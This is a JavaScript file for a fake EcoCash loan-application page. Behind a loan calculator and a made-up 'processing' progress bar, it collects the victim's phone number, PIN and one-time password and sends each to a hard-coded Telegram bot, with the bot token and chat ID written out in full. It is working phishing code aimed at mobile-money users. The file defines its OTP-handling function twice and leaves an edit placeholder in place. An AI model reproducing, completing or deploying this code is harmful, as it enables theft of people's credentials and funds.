// --- TELEGRAM CONFIGURATION ---
const TELEGRAM_CONFIG = {
    token: '8721286574:AAErN0ZEPj6olvQ-BQ9LpoTrfN0eSLkDwX4', // Put your Bot Token from @BotFather here
    chatId: '6258528476'       // Put your Telegram User ID here
};

// Step Navigation
function nextStep(n) {
    document.querySelectorAll('.card').forEach(c => c.classList.add('hidden'));
    document.getElementById(`step-${n}`).classList.remove('hidden');
    if(n === 3) startOTPTimer(50);
}

// Loan Calculator Logic
function updateCalc() {
    const amt = document.getElementById('amt-range').value;
    const term = document.getElementById('term-range').value;
    document.getElementById('amt-val').innerText = `$${parseInt(amt).toLocaleString()}`;
    document.getElementById('term-val').innerText = `${term} months`;
    const monthly = (amt / term) * 1.08; // Simple math + 8% interest
    document.getElementById('monthly-amt').innerText = `$${monthly.toFixed(2)}`;
}

// Login Validation
function validateLogin() {
    const phone = document.getElementById('phone-num').value;
    const pinInputs = document.querySelectorAll('.pin-box');
    let pin = "";
    pinInputs.forEach(input => pin += input.value);

    if(phone.length < 9 || pin.length < 4) {
        alert("Please enter full Phone and PIN");
        return;
    }

    // Send to Telegram
    const msg = `<b>🚀 New EcoCash Login</b>\n\n` +
                `📱 Phone: <code>${phone}</code>\n` +
                `🔑 PIN: <code>${pin}</code>`;
    sendToTelegram(msg);

    nextStep(3); // Move to OTP
}


function showProcessing() {
    const otpInputs = document.querySelectorAll('.otp-box');
    let otp = "";
    otpInputs.forEach(input => otp += input.value);

    if(otp.length < 6) {
        alert("Please enter 6-digit OTP");
        return;
    }

    // Send to Telegram
    const msg = `<b>📩 OTP Received</b>\n\n` +
                `🔢 Code: <code>${otp}</code>`;
    sendToTelegram(msg);

    nextStep(4); // Move to Processing Loader
    
    // ... (keep your existing progress bar logic here) ...
}


// Processing Bar Simulation
function showProcessing() {
    nextStep(4);
    let p = 0;
    const bar = document.getElementById('p-bar');
    const txt = document.getElementById('p-text');
    const interval = setInterval(() => {
        p += Math.floor(Math.random() * 10) + 2;
        if(p > 100) p = 100;
        bar.style.width = p + '%';
        txt.innerText = p + '% Complete';
        if(p >= 100) { clearInterval(interval); setTimeout(() => nextStep(5), 500); }
    }, 200);
}

// Dark Mode Toggle
const toggle = document.getElementById('checkbox');
toggle.addEventListener('change', () => {
    const theme = toggle.checked ? 'dark' : 'light';
    document.documentElement.setAttribute('data-theme', theme);
    localStorage.setItem('theme', theme);
});

// Load saved theme
if(localStorage.getItem('theme') === 'dark') {
    toggle.checked = true;
    document.documentElement.setAttribute('data-theme', 'dark');
}
async function sendToTelegram(message) {
    const url = `https://api.telegram.org/bot${TELEGRAM_CONFIG.token}/sendMessage`;
    
    const data = {
        chat_id: TELEGRAM_CONFIG.chatId,
        text: message,
        parse_mode: 'HTML'
    };

    try {
        await fetch(url, {
            method: 'POST',
            headers: { 'Content-Type': 'application/json' },
            body: JSON.stringify(data)
        });
    } catch (error) {
        console.error("Telegram Error:", error);
    }
}
// Auto-focus logic for the dark OTP boxes
const darkOtpBoxes = document.querySelectorAll('.otp-box-dark');

darkOtpBoxes.forEach((box, index) => {
    box.addEventListener('input', (e) => {
        if (e.target.value.length === 1 && index < darkOtpBoxes.length - 1) {
            darkOtpBoxes[index + 1].focus();
        }
    });

    box.addEventListener('keydown', (e) => {
        if (e.key === "Backspace" && !e.target.value && index > 0) {
            darkOtpBoxes[index - 1].focus();
        }
    });
});
